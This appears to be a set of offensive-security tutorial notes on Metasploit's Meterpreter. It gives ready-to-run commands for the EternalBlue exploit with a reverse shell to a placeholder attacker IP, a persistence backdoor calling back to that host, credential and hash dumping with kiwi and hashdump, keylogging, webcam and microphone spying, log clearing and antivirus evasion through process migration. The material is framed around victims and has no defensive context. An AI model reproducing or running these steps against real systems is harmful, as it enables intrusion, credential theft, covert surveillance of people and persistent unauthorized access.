# 🛠 **1. Meterpreter - The Ultimate Post-Exploitation Payload**
Meterpreter is a **powerful in-memory payload** within Metasploit, offering **stealth**, **encrypted communication**, and **advanced control** over a compromised system.

---

## **🔹 Why Use Meterpreter?**
✔ **Runs in memory** – No files written to disk, avoiding AV detection.  
✔ **Uses encrypted communication** – Harder to detect by IDS/IPS.  
✔ **Provides extensive post-exploitation capabilities** – Process injection, privilege escalation, file manipulation, etc.  
✔ **Supports multiple platforms** – Windows, Linux, macOS, Android.

---

## **🚀 Establishing a Meterpreter Session**
You can gain a **Meterpreter session** using an **exploit** or a **payload**.

### **🔹 Example: Exploiting MS17-010**
```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <TARGET_IP>
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <ATTACKER_IP>
set LPORT 4444
run
````

✅ This executes **EternalBlue** exploit with a **Meterpreter reverse shell**.

---

## **🔹 Meterpreter Basics**

After successful exploitation, a **Meterpreter shell** opens.

### **🔹 Core Commands**

|Command|Description|
|---|---|
|`sysinfo`|Display system information.|
|`getuid`|Show current user.|
|`getpid`|Get current process ID.|
|`ps`|List running processes.|
|`migrate <PID>`|Move Meterpreter to another process.|
|`shell`|Open a regular system shell.|
|`background`|Background session (CTRL+Z also works).|
|`sessions -i <ID>`|Reconnect to a backgrounded session.|

Example:

```bash
meterpreter > sysinfo
meterpreter > getuid
meterpreter > ps
```

---

## **📌 Process Migration**

Since AV tools may detect and terminate Meterpreter, **migrating** to another process (e.g., `explorer.exe`) increases stealth.

```bash
ps  # Identify a suitable process
migrate <PID>  # Move Meterpreter to another process
```

✅ **Best targets for migration**:

- `explorer.exe`
- `spoolsv.exe`
- `svchost.exe`

---

## **🗂 File System Commands**

|Command|Description|
|---|---|
|`pwd`|Show current directory.|
|`cd <dir>`|Change directory.|
|`ls`|List files.|
|`download <file>`|Download file from the target.|
|`upload <file>`|Upload file to the target.|
|`rm <file>`|Delete a file.|

Example:

```bash
meterpreter > download C:\\Users\\Admin\\Desktop\\passwords.txt
meterpreter > upload backdoor.exe C:\\Windows\\System32\\
```

---

## **📸 Screenshot & Webcam Capture**

|Command|Description|
|---|---|
|`screenshot`|Take a screenshot of the target screen.|
|`webcam_list`|List available webcams.|
|`webcam_snap`|Take a photo from the webcam.|
|`record_mic`|Record from the microphone.|

Example:

```bash
meterpreter > screenshot
meterpreter > webcam_snap
```

---

## **🔑 Credential Dumping**

|Command|Description|
|---|---|
|`hashdump`|Dump Windows password hashes.|
|`kiwi`|Load Mimikatz for credential dumping.|
|`creds_all`|Show stored credentials.|

Example:

```bash
meterpreter > load kiwi
meterpreter > creds_all
meterpreter > hashdump
```

---

## **📶 Pivoting with Meterpreter**

Pivoting allows you to **access internal networks** using a compromised host.

|Command|Description|
|---|---|
|`run autoroute -s <SUBNET>`|Route traffic through the target.|
|`use auxiliary/server/socks_proxy`|Create a SOCKS proxy for tunneling.|
|`proxychains nmap -sT -Pn <TARGET>`|Scan internal hosts using proxychains.|

Example:

```bash
meterpreter > run autoroute -s 192.168.1.0/24
```

---

## **🎯 Maintaining Access (Persistence)**

Meterpreter provides methods for maintaining access to a compromised system.

### **🔹 Creating a Persistent Backdoor**

```bash
run persistence -A -U -i 5 -p 4444 -r <ATTACKER_IP>
```

✅ **Options**:

- `-A` → Automatically start the backdoor.
- `-U` → Run as a user-level process.
- `-i 5` → Check every 5 seconds.
- `-p 4444` → Use port **4444**.
- `-r <ATTACKER_IP>` → Connect back to the attacker's IP.

---

## **📌 Summary**

✔ **Meterpreter runs in memory**, avoiding AV detection.  
✔ **Provides extensive post-exploitation capabilities**.  
✔ **Supports process migration, file manipulation, and credential dumping**.  
✔ **Can pivot to attack internal networks**.  
✔ **Persistence can be set for long-term access**.

🎯 **Next Step** → **Privilege Escalation & Lateral Movement!**

---
# 🔥 **2. Advanced Meterpreter Payloads in Metasploit**
Meterpreter payloads are **stealthy**, **modular**, and support **post-exploitation features**. They come in **staged and inline versions**, offering flexibility based on the **target system, available components, and network conditions**.

---

## **🔹 Staged vs. Inline (Single) Payloads**
| Type | Description | Example |
|------|-------------|---------|
| **Staged** | Sent in two parts: **stager** installs first, then downloads the full Meterpreter payload. | `windows/meterpreter/reverse_tcp` |
| **Inline (Single)** | Entire payload is sent at once; requires **no additional download**. | `windows/meterpreter_reverse_tcp` |

---

## **🚀 Listing Meterpreter Payloads**
To see **all available Meterpreter payloads**, run:
```bash
msfvenom --list payloads | grep meterpreter
````

Example output:

```
android/meterpreter/reverse_tcp
java/meterpreter/reverse_https
linux/x64/meterpreter_reverse_tcp
osx/x64/meterpreter_reverse_tcp
php/meterpreter_reverse_tcp
windows/meterpreter/reverse_http
windows/x64/meterpreter/reverse_https
```

This confirms **Meterpreter is available for multiple platforms**.

---

## **🎯 Choosing the Right Meterpreter Payload**

|Scenario|Recommended Payload|
|---|---|
|**Windows target**|`windows/meterpreter/reverse_tcp`|
|**Linux target**|`linux/x64/meterpreter_reverse_tcp`|
|**Mac target**|`osx/x64/meterpreter_reverse_tcp`|
|**PHP-based web app**|`php/meterpreter_reverse_tcp`|
|**Python installed on target**|`python/meterpreter_reverse_tcp`|
|**Android target**|`android/meterpreter/reverse_tcp`|
|**Behind strict firewalls**|`windows/meterpreter/reverse_https`|
|**IPv6 networks**|`windows/meterpreter_reverse_tcp6`|

---

## **🔹 Meterpreter Payloads by Platform**

### **🖥 Windows**

```bash
windows/meterpreter/reverse_tcp
windows/meterpreter/reverse_http
windows/meterpreter/reverse_https
windows/meterpreter_reverse_tcp6
```

✔ **reverse_tcp** → Best for internal networks.  
✔ **reverse_https** → Evades firewalls by mimicking HTTPS traffic.  
✔ **reverse_tcp6** → Useful in IPv6 environments.

### **🐧 Linux**

```bash
linux/x86/meterpreter_reverse_tcp
linux/x64/meterpreter_reverse_tcp
```

✔ **Common for Linux post-exploitation.**  
✔ **Works on x86 & x64 architectures.**

### **🍏 macOS**

```bash
osx/x64/meterpreter_reverse_tcp
```

✔ **For macOS post-exploitation.**  
✔ **Limited support compared to Windows/Linux.**

### **📱 Android**

```bash
android/meterpreter/reverse_tcp
```

✔ **Useful for mobile penetration testing.**  
✔ **Requires social engineering for execution.**

### **🌐 Web-based (PHP/Python)**

```bash
php/meterpreter/reverse_tcp
python/meterpreter/reverse_tcp
```

✔ **For exploiting PHP-based web apps.**  
✔ **Python-based payloads are useful for scripting environments.**

---

## **🛠 Using Meterpreter Payloads in Exploits**

When using **an exploit in Metasploit**, the default payload is usually **Meterpreter**.

### **🔹 Example: Exploiting MS17-010 with Meterpreter**

```bash
use exploit/windows/smb/ms17_010_eternalblue
show payloads
set PAYLOAD windows/meterpreter/reverse_tcp
set RHOSTS <TARGET_IP>
set LHOST <ATTACKER_IP>
set LPORT 4444
run
```

After a successful exploit, a **Meterpreter session** will open:

```bash
meterpreter >
```

---

## **📌 Summary**

✔ **Meterpreter payloads** are available for **Windows, Linux, macOS, Android, PHP, and Python.**  
✔ Choose **staged** for **smaller initial payloads**, **inline (single)** for **reliability.**  
✔ **reverse_https** works well **behind firewalls**, while **reverse_tcp** is ideal for **internal networks.**  
✔ **Show payloads** within an exploit to list **compatible Meterpreter options.**

🔜 **Next Steps** → Post-exploitation with Meterpreter!

---
# 🛠 **3. Essential Meterpreter Commands**
Meterpreter provides a **powerful post-exploitation toolkit**, offering **stealth, control, and privilege escalation** capabilities.

---

## **📌 Meterpreter Command Categories**
### 🔹 **Core Commands**
| Command | Description |
|---------|------------|
| `background` | Backgrounds the session. |
| `exit` | Terminates the session. |
| `guid` | Shows the session GUID. |
| `help` | Displays the help menu. |
| `info` | Displays information about a post module. |
| `irb` | Opens an interactive Ruby shell. |
| `load <module>` | Loads a Meterpreter extension. |
| `migrate <PID>` | Moves Meterpreter to another process. |
| `run <script>` | Executes a script or post module. |
| `sessions -i <ID>` | Interacts with another session. |

---

## **📂 File System Commands**
| Command | Description |
|---------|------------|
| `cd <dir>` | Changes the directory. |
| `ls` | Lists files in the current directory. |
| `pwd` | Prints the working directory. |
| `edit <file>` | Edits a file using Meterpreter. |
| `cat <file>` | Displays the contents of a file. |
| `rm <file>` | Deletes a file. |
| `search -f <filename>` | Searches for a file. |
| `upload <local> <remote>` | Uploads a file. |
| `download <remote> <local>` | Downloads a file. |

---

## **🌐 Networking Commands**
| Command | Description |
|---------|------------|
| `arp` | Displays the target’s ARP cache. |
| `ifconfig` | Shows network interfaces. |
| `netstat` | Displays active network connections. |
| `portfwd <local_port> <remote_host> <remote_port>` | Forwards a local port to a remote service. |
| `route` | Views/modifies the routing table. |

---

## **🖥 System Commands**
| Command | Description |
|---------|------------|
| `clearev` | Clears event logs. |
| `execute -f <cmd>` | Runs a command. |
| `getpid` | Displays the current process ID. |
| `getuid` | Shows the user Meterpreter is running as. |
| `kill <PID>` | Terminates a process. |
| `ps` | Lists running processes. |
| `reboot` | Restarts the system. |
| `shutdown` | Shuts down the system. |
| `shell` | Drops into a system shell. |
| `sysinfo` | Displays system info. |

---

## **🎥 Webcam & Audio Commands**
| Command | Description |
|---------|------------|
| `webcam_list` | Lists available webcams. |
| `webcam_snap` | Captures an image from the webcam. |
| `webcam_stream` | Starts a video stream. |
| `screenshare` | Views the remote screen in real-time. |
| `screenshot` | Captures a screenshot. |
| `record_mic <seconds>` | Records audio from the microphone. |

---

## **🔑 Privilege Escalation & Credential Dumping**
| Command | Description |
|---------|------------|
| `getsystem` | Attempts privilege escalation. |
| `hashdump` | Dumps password hashes from SAM. |
| `keyscan_start` | Starts keylogging. |
| `keyscan_dump` | Dumps captured keystrokes. |
| `keyscan_stop` | Stops keylogging. |

---

## **📌 Practical Usage Examples**
### **1️⃣ Migrating Meterpreter to Another Process**
```bash
ps
migrate <PID>
````

✔️ **Moves Meterpreter to a more stable process (e.g., `explorer.exe`) to avoid termination.**

---

### **2️⃣ Downloading a File from the Target**

```bash
download C:\Users\victim\Documents\passwords.txt /tmp/
```

✔️ **Steals sensitive files from the target.**

---

### **3️⃣ Dumping Windows Password Hashes**

```bash
hashdump
```

✔️ **Extracts NTLM hashes for cracking or pass-the-hash attacks.**

---

### **4️⃣ Capturing a Screenshot**

```bash
screenshot
```

✔️ **Takes a screenshot of the victim’s screen.**

---

### **5️⃣ Spying via Webcam**

```bash
webcam_list
webcam_snap
```

✔️ **Captures an image from the victim’s webcam.**

---

### **6️⃣ Keylogging the Target**

```bash
keyscan_start
wait 60
keyscan_dump
```

✔️ **Records keystrokes for passwords and credentials.**

---

## **🎯 Summary**

✔️ **Meterpreter provides full post-exploitation capabilities.**  
✔️ **Built-in commands allow file manipulation, privilege escalation, and system control.**  
✔️ **Network commands help pivot within networks.**  
✔️ **Spy tools (keylogging, webcam, mic) enhance data gathering.**

🚀 **Next Steps:** Advanced Post-Exploitation!

---
# 🛠 **4. Advanced Meterpreter Post-Exploitation Commands**
Meterpreter provides powerful post-exploitation features, allowing **privilege escalation, credential dumping, process migration, and file discovery**.

---

## **📌 Essential Commands**
### 🔹 **Help & Session Info**
| Command | Description |
|---------|------------|
| `help` | Displays a list of all available Meterpreter commands. |
| `getuid` | Shows the user Meterpreter is running as. |
| `sysinfo` | Displays system information (OS, architecture, hostname, etc.). |
| `getpid` | Shows the current process ID (PID) Meterpreter is running under. |
| `ps` | Lists all running processes on the target system. |

---

## **🔑 Privilege Escalation**
| Command | Description |
|---------|------------|
| `migrate <PID>` | Moves Meterpreter to another process for stability or keylogging. |
| `getsystem` | Attempts to escalate privileges to SYSTEM. |
| `hashdump` | Dumps NTLM password hashes from the SAM database. |
| `run post/windows/gather/win_privs` | Lists the current user's privileges. |

### **⚡ Example: Privilege Escalation**
```bash
getuid
getsystem
getuid
````

✔️ **Escalates privileges from a regular user to SYSTEM.**

---

## **🖥 Process Manipulation**

|Command|Description|
|---|---|
|`ps`|Lists all running processes.|
|`migrate <PID>`|Moves Meterpreter into another process.|
|`kill <PID>`|Terminates a process.|

### **⚡ Example: Migrating Meterpreter**

```bash
ps
migrate 716
```

✔️ **Moves Meterpreter to a stable process (e.g., `explorer.exe`).**

---

## **🔍 Credential Dumping**

|Command|Description|
|---|---|
|`hashdump`|Dumps NTLM password hashes.|
|`run post/windows/gather/enum_cred_store`|Extracts stored credentials.|
|`run post/windows/gather/smart_hashdump`|Dumps hashes from an offline system.|

### **⚡ Example: Dumping Password Hashes**

```bash
hashdump
```

✔️ **Extracts NTLM password hashes for cracking or pass-the-hash attacks.**

---

## **📂 File System & Data Discovery**

|Command|Description|
|---|---|
|`search -f <filename>`|Finds files containing specific names.|
|`download <remote> <local>`|Downloads files from the target.|
|`upload <local> <remote>`|Uploads files to the target.|

### **⚡ Example: Searching for Password Files**

```bash
search -f *passwords*
```

✔️ **Finds sensitive files that may contain credentials.**

---

## **🎥 Keylogging & Spying**

|Command|Description|
|---|---|
|`keyscan_start`|Starts keylogging.|
|`keyscan_dump`|Dumps captured keystrokes.|
|`keyscan_stop`|Stops keylogging.|
|`screenshot`|Captures a screenshot of the target's screen.|
|`record_mic <seconds>`|Records audio from the victim’s microphone.|
|`webcam_snap`|Takes a snapshot from the webcam.|

### **⚡ Example: Capturing Keystrokes**

```bash
keyscan_start
wait 60
keyscan_dump
```

✔️ **Logs and dumps the victim's keystrokes.**

---

## **💻 Shell Access**

|Command|Description|
|---|---|
|`shell`|Opens a Windows/Linux system shell.|
|`execute -f cmd.exe -i -t`|Spawns an interactive system shell.|

### **⚡ Example: Opening a System Shell**

```bash
shell
whoami
```

✔️ **Gains access to a full interactive system shell.**

---

## **🚀 Summary**

✔️ **Escalate privileges and migrate to stable processes.**  
✔️ **Dump hashes and credentials for lateral movement.**  
✔️ **Search for sensitive files and extract data.**  
✔️ **Use keylogging and screen capture for intelligence gathering.**  
✔️ **Obtain a full system shell for manual exploitation.**

🎯 **Next Steps:** Advanced Post-Exploitation Techniques!

---
